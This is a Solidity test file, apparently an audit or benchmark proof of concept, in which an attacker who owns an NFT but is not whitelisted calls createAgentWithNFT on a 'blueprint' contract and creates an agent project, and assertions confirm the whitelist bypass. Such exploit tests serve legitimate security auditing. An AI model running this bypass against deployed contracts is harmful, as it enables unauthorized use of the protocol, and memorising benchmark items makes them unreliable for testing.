// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        bytes32 attackerProjectId = keccak256("attacker-project-whitelist-bypass");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        _attacker(attacker);

        // Admin setup: point the protocol at a real NFT contract.
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Attacker is not whitelisted but owns an NFT.
        nft.mint(attacker, tokenId);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            attackerProjectId,
            base64Proposal,
            address(0),
            serverURL,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: non-whitelisted attacker created an agent/project.
        assertEq(blueprint.getLatestUserProjectID(attacker), attackerProjectId, "project not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "NFT not marked Pickup");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
